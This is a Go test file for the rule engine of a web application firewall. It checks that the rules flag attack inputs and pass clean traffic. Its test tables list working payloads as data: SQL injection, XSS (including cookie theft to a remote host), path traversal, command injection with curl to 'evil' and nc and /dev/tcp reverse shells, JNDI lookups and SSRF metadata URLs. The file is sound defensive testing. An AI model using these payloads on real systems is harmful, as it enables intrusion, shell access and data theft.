package rules

import (
	"slices"
	"strings"
	"testing"

	"github.com/LorieL06/loriel-shield/internal/normalize"
)

func mustEngine(t testing.TB, opts Options) *Engine {
	t.Helper()
	e, err := New(opts)
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	return e
}

func queryInput(raw ...string) *Input {
	in := &Input{Path: "/search"}
	for _, v := range raw {
		in.Query = append(in.Query, normalize.Query(v))
	}
	return in
}

func pathInput(raw string) *Input {
	return &Input{Path: normalize.Text(raw)}
}

func ids(matches []Match) []string {
	out := make([]string, 0, len(matches))
	for _, m := range matches {
		out = append(out, m.RuleID)
	}
	return out
}

func TestBuiltinRules(t *testing.T) {
	e := mustEngine(t, Options{})
	tests := []struct {
		name  string
		input *Input
		want  string
	}{
		{"union select", queryInput("1 UNION SELECT username,password FROM users"), "SQLI-001"},
		{"union all select encoded", queryInput("1%20UNION%20ALL%20SELECT%20null"), "SQLI-001"},
		{"union comment evasion", queryInput("1/**/UNION/**/SELECT/**/1"), "SQLI-001"},
		{"union versioned comment", queryInput("1 /*!50000UNION*/ /*!50000SELECT*/ 1"), "SQLI-001"},
		{"union paren", queryInput("1 union(select 1)"), "SQLI-001"},
		{"classic tautology", queryInput("admin' OR '1'='1"), "SQLI-002"},
		{"numeric tautology", queryInput("1 or 1=1"), "SQLI-002"},
		{"tautology with comment", queryInput("x'/**/or/**/'a'='a"), "SQLI-002"},
		{"or true", queryInput("' or true--"), "SQLI-002"},
		{"sleep", queryInput("1 AND SLEEP(5)"), "SQLI-003"},
		{"pg_sleep", queryInput("1;select pg_sleep(10)"), "SQLI-003"},
		{"waitfor", queryInput("1'; WAITFOR DELAY '0:0:5'--"), "SQLI-003"},
		{"benchmark", queryInput("benchmark(1000000,md5(1))"), "SQLI-003"},
		{"stacked drop", queryInput("1; DROP TABLE users"), "SQLI-004"},
		{"quote comment", queryInput("admin'--"), "SQLI-004"},
		{"quote hash", queryInput("admin')#"), "SQLI-004"},
		{"information schema", queryInput("x from information_schema.tables"), "SQLI-005"},
		{"load file", queryInput("load_file('/etc/hosts')"), "SQLI-005"},
		{"into outfile", queryInput("select 1 into outfile '/tmp/x'"), "SQLI-005"},
		{"version", queryInput("@@version"), "SQLI-005"},
		{"script tag", queryInput("<script>alert(1)</script>"), "XSS-001"},
		{"double encoded script", queryInput("%253Cscript%253Ealert(1)%253C%252Fscript%253E"), "XSS-001"},
		{"script spaced", queryInput("< ScRiPt >"), "XSS-001"},
		{"img onerror", queryInput("<img src=x onerror=alert(1)>"), "XSS-002"},
		{"svg onload slash", queryInput("<svg/onload=confirm(1)>"), "XSS-002"},
		{"entity encoded tag", queryInput("&lt;body onload=x()&gt;"), "XSS-002"},
		{"javascript uri", queryInput("javascript:alert(1)"), "XSS-003"},
		{"data html", queryInput("data:text/html;base64,PHNjcmlwdD4="), "XSS-003"},
		{"document cookie", queryInput("fetch('//x/'+document.cookie)"), "XSS-004"},
		{"alert template", queryInput("alert`1`"), "XSS-004"},
		{"fromcharcode", queryInput("String.fromCharCode(88,83,83)"), "XSS-004"},
		{"iframe", queryInput("<iframe src=//evil>"), "XSS-005"},
		{"fullwidth iframe", queryInput("%uFF1Ciframe src=x%uFF1E"), "XSS-005"},
		{"traversal path", pathInput("/static/../../etc/hosts"), "TRAV-001"},
		{"traversal double encoded path", pathInput("/files/%252e%252e%252f%252e%252e%252fapp.conf"), "TRAV-001"},
		{"traversal backslash", queryInput(`..\..\boot`), "TRAV-001"},
		{"traversal tomcat", pathInput("/app/..;/manager/html"), "TRAV-001"},
		{"traversal param", queryInput("file=../../../secret"), "TRAV-001"},
		{"etc passwd", queryInput("/etc/passwd"), "TRAV-002"},
		{"proc self", queryInput("/proc/self/environ"), "TRAV-002"},
		{"windows path", queryInput(`C:\Windows\System32\drivers`), "TRAV-002"},
		{"win ini", queryInput("win.ini"), "TRAV-002"},
		{"semicolon id", queryInput("127.0.0.1; id"), "CMDI-001"},
		{"pipe cat", queryInput("x | cat /etc/hosts"), "CMDI-001"},
		{"and whoami", queryInput("a%26%26whoami"), "CMDI-001"},
		{"backtick", queryInput("`uname -a`"), "CMDI-001"},
		{"subshell", queryInput("$(curl http://evil/x)"), "CMDI-001"},
		{"newline injection", queryInput("8.8.8.8%0aid"), "CMDI-002"},
		{"ifs evasion", queryInput("cat${IFS}x"), "CMDI-003"},
		{"bin sh", queryInput("/bin/bash -i"), "CMDI-003"},
		{"reverse shell nc", queryInput("nc 10.0.0.1 4444 -e sh"), "CMDI-003"},
		{"dev tcp", queryInput("bash -i >& /dev/tcp/10.0.0.1/8080 0>&1"), "CMDI-003"},
		{"jndi header", &Input{Path: "/", Headers: []string{normalize.Text("${jndi:ldap://evil/a}")}}, "JNDI-001"},
		{"jndi obfuscated", &Input{Path: "/", UserAgent: normalize.Text("${${lower:j}ndi:rmi://x/y}")}, "JNDI-001"},
		{"jndi default value", queryInput("${${::-j}${::-n}di:ldap://x}"), "JNDI-001"},
		{"metadata ip", queryInput("http://169.254.169.254/latest/meta-data/"), "SSRF-001"},
		{"gcp metadata", queryInput("http://metadata.google.internal/computeMetadata/v1/"), "SSRF-001"},
		{"decimal metadata", queryInput("http://2852039166/"), "SSRF-001"},
		{"gopher scheme", queryInput("gopher://127.0.0.1:6379/_"), "SSRF-001"},
		{"sqlmap ua", &Input{Path: "/", UserAgent: normalize.Text("sqlmap/1.8#stable (https://sqlmap.org)")}, "SCAN-001"},
		{"nuclei ua", &Input{Path: "/", UserAgent: normalize.Text("Mozilla/5.0 Nuclei - Open-source project")}, "SCAN-001"},
		{"dotenv", pathInput("/.env"), "FILE-001"},
		{"dotenv variant", pathInput("/app/.env.production"), "FILE-001"},
		{"git config", pathInput("/.git/config"), "FILE-001"},
		{"encoded git", pathInput("/%2Egit/HEAD"), "FILE-001"},
		{"htpasswd", pathInput("/.htpasswd"), "FILE-001"},
		{"backup file", pathInput("/index.php.bak"), "FILE-002"},
		{"sql dump", pathInput("/backup/db.sql"), "FILE-002"},
		{"wp-config", pathInput("/wp-config.php"), "FILE-002"},
		{"server status", pathInput("/server-status"), "FILE-002"},
		{"wp admin", pathInput("/wp-admin/install.php"), "FILE-003"},
		{"xmlrpc", pathInput("/xmlrpc.php"), "FILE-003"},
		{"body sqli", &Input{Path: "/login", Body: []string{normalize.Query("' or 'x'='x")}}, "SQLI-002"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := ids(e.Evaluate(tt.input))
			if !slices.Contains(got, tt.want) {
				t.Fatalf("expected %s, got %v (input %+v)", tt.want, got, tt.input)
			}
		})
	}
}

func TestCleanTrafficDoesNotMatch(t *testing.T) {
	e := mustEngine(t, Options{})
	clean := []*Input{
		queryInput("q=golang reverse proxy", "page=2", "sort=id"),
		queryInput("name=O'Brien", "city=Diyarbakır"),
		queryInput("email=bora@example.com", "redirect=/dashboard"),
		queryInput("title=Tom & Jerry", "tags=cats,dogs"),
		queryInput("search=select a union representative"),
		queryInput("msg=wait... what?", "price=10-20"),
		queryInput("url=https://example.com/docs?a=1"),
		queryInput("text=1 < 2 and 3 > 2"),
		queryInput("comment=I'd like to order or cancel"),
		pathInput("/api/v1/users/42/orders"),
		pathInput("/.well-known/acme-challenge/abc"),
		pathInput("/static/app.min.js"),
		pathInput("/blog/2026/12/how-to-use-sql"),
		pathInput("/docs/evaluate-results"),
		{Path: "/", UserAgent: normalize.Text("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36")},
		{Path: "/", UserAgent: normalize.Text("curl/8.11.0")},
		{Path: "/", Headers: []string{normalize.Text("application/json"), normalize.Text("gzip, deflate, br")}},
		{Path: "/api", Body: []string{"hello world", "price: 10$ (discount)", "see you at 5 or 6"}},
	}
	for _, in := range clean {
		if got := e.Evaluate(in); len(got) != 0 {
			t.Errorf("false positive %v for %+v", ids(got), in)
		}
	}
}

func TestDisabledAndLogOnly(t *testing.T) {
	e := mustEngine(t, Options{Disabled: []string{"SQLI-001"}, LogOnly: []string{"SQLI-002"}})
	if got := ids(e.Evaluate(queryInput("1 union select 1"))); slices.Contains(got, "SQLI-001") {
		t.Fatalf("disabled rule matched: %v", got)
	}
	m := e.Evaluate(queryInput("1 or 1=1"))
	if len(m) == 0 || m[0].RuleID != "SQLI-002" || m[0].Action != ActionLog {
		t.Fatalf("expected log only SQLI-002, got %+v", m)
	}
	fresh := mustEngine(t, Options{})
	if m := fresh.Evaluate(queryInput("1 or 1=1")); m[0].Action != ActionBlock {
		t.Fatal("log_only on one engine must not leak into another engine")
	}
}

func TestWordPressSiteAllowsWPPaths(t *testing.T) {
	e := mustEngine(t, Options{WordPress: true})
	if got := e.Evaluate(pathInput("/wp-admin/")); len(got) != 0 {
		t.Fatalf("wordpress site should allow wp-admin, got %v", ids(got))
	}
	if got := ids(e.Evaluate(pathInput("/wp-config.php"))); !slices.Contains(got, "FILE-002") {
		t.Fatal("wp-config.php must still be blocked on wordpress sites")
	}
}

func TestCustomRules(t *testing.T) {
	e := mustEngine(t, Options{Custom: []Custom{
		{ID: "C-1", Targets: []string{"path"}, Pattern: `^/Internal/`},
		{ID: "C-2", Targets: []string{"headers", "user_agent"}, Pattern: `evilcorp`, Action: "log"},
	}})
	m := e.Evaluate(pathInput("/internal/metrics"))
	if len(m) != 1 || m[0].RuleID != "C-1" || m[0].Action != ActionBlock || m[0].Target != TargetPath {
		t.Fatalf("custom path rule: %+v", m)
	}
	m = e.Evaluate(&Input{Path: "/", UserAgent: "evilcorp-bot"})
	if len(m) != 1 || m[0].Action != ActionLog || m[0].Category != "custom" {
		t.Fatalf("custom ua rule: %+v", m)
	}
}

func TestNewErrors(t *testing.T) {
	tests := []struct {
		name string
		opts Options
		want string
	}{
		{"unknown disabled", Options{Disabled: []string{"NOPE"}}, "unknown rule"},
		{"unknown log only", Options{LogOnly: []string{"NOPE"}}, "unknown rule"},
		{"clash", Options{Custom: []Custom{{ID: "SQLI-001", Targets: []string{"path"}, Pattern: "x"}}}, "clashes"},
		{"bad regex", Options{Custom: []Custom{{ID: "X", Targets: []string{"path"}, Pattern: "("}}}, "custom rule"},
		{"bad target", Options{Custom: []Custom{{ID: "X", Targets: []string{"cookie"}, Pattern: "x"}}}, "unknown target"},
		{"no target", Options{Custom: []Custom{{ID: "X", Pattern: "x"}}}, "no targets"},
		{"bad action", Options{Custom: []Custom{{ID: "X", Targets: []string{"path"}, Pattern: "x", Action: "drop"}}}, "unknown action"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			_, err := New(tt.opts)
			if err == nil || !strings.Contains(err.Error(), tt.want) {
				t.Fatalf("got %v, want error containing %q", err, tt.want)
			}
		})
	}
}

func TestRulesInfo(t *testing.T) {
	e := mustEngine(t, Options{})
	info := e.Rules()
	if len(info) != e.Len() || len(info) != len(builtinSpecs) {
		t.Fatalf("info len %d, engine %d, specs %d", len(info), e.Len(), len(builtinSpecs))
	}
	seen := map[string]bool{}
	for _, r := range info {
		if seen[r.ID] {
			t.Fatalf("duplicate id %s", r.ID)
		}
		seen[r.ID] = true
		if r.OWASP == "" || r.Targets == "" || r.Description == "" {
			t.Fatalf("incomplete rule info %+v", r)
		}
	}
}

func TestBuiltinHintsAreNecessary(t *testing.T) {
	samples := map[string]string{
		"SQLI-001": "1 union select 1",
		"SQLI-002": "' or 1=1",
		"SQLI-003": "sleep(1)",
		"SQLI-004": "1; drop table x",
		"SQLI-005": "information_schema",
		"XSS-001":  "<script>",
		"XSS-002":  "<a onclick=x>",
		"XSS-003":  "javascript:x",
		"XSS-004":  "alert(1)",
		"XSS-005":  "<iframe>",
		"TRAV-001": "../x",
		"TRAV-002": "/etc/passwd",
		"CMDI-001": "; id",
		"CMDI-002": "\nid",
		"CMDI-003": "/bin/sh",
		"JNDI-001": "${jndi:x}",
		"SSRF-001": "169.254.169.254",
		"SCAN-001": "nikto",
		"FILE-001": "/.env",
		"FILE-002": "/x.bak",
		"FILE-003": "/wp-admin/",
	}
	for _, r := range Builtin() {
		s, ok := samples[r.ID]
		if !ok {
			t.Errorf("no sample for %s", r.ID)
			continue
		}
		if !r.re.MatchString(s) {
			t.Errorf("%s regex does not match its sample %q", r.ID, s)
		}
		if !r.test(s) {
			t.Errorf("%s hints reject its own sample %q", r.ID, s)
		}
	}
}

func TestTargetString(t *testing.T) {
	if got := (TargetPath | TargetBody).String(); got != "path,body" {
		t.Fatalf("got %q", got)
	}
	if _, err := ParseTarget("nope"); err == nil {
		t.Fatal("expected error")
	}
}

func TestStripSQLComments(t *testing.T) {
	tests := map[string]string{
		"union/**/select":         "union select",
		"union/*junk*/select":     "union select",
		"/*!50000union*/ select":  " union  select",
		"no comments here at all": "no comments here at all",
	}
	for in, want := range tests {
		if got := StripSQLComments(in); got != want {
			t.Errorf("StripSQLComments(%q) = %q, want %q", in, got, want)
		}
	}
}

func benchInputs() (clean, attack *Input) {
	clean = &Input{
		Path:      normalize.Text("/api/v1/products/1337/reviews"),
		Query:     []string{normalize.Query("page"), normalize.Query("3"), normalize.Query("sort"), normalize.Query("newest"), normalize.Query("q"), normalize.Query("wireless headphones")},
		Body:      []string{normalize.Query("rating"), "5", normalize.Query("comment"), normalize.Query("Great sound, battery lasts all week.")},
		UserAgent: normalize.Text("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"),
		Headers:   []string{"text/html,application/xhtml+xml", "en-us,en;q=0.9", "gzip, deflate, br", "keep-alive"},
	}
	attack = &Input{
		Path:      normalize.Text("/search"),
		Query:     []string{normalize.Query("q"), normalize.Query("1%27%20UNION%2F**%2FSELECT%20password%20FROM%20users--")},
		UserAgent: normalize.Text("sqlmap/1.8"),
	}
	return clean, attack
}

func BenchmarkEvaluateClean(b *testing.B) {
	e := mustEngine(b, Options{})
	clean, _ := benchInputs()
	b.ReportAllocs()
	for b.Loop() {
		if len(e.Evaluate(clean)) != 0 {
			b.Fatal("unexpected match")
		}
	}
}

func BenchmarkEvaluateAttack(b *testing.B) {
	e := mustEngine(b, Options{})
	_, attack := benchInputs()
	b.ReportAllocs()
	for b.Loop() {
		if len(e.Evaluate(attack)) == 0 {
			b.Fatal("expected match")
		}
	}
}

func BenchmarkEvaluateCleanParallel(b *testing.B) {
	e := mustEngine(b, Options{})
	clean, _ := benchInputs()
	b.ReportAllocs()
	b.RunParallel(func(pb *testing.PB) {
		for pb.Next() {
			e.Evaluate(clean)
		}
	})
}
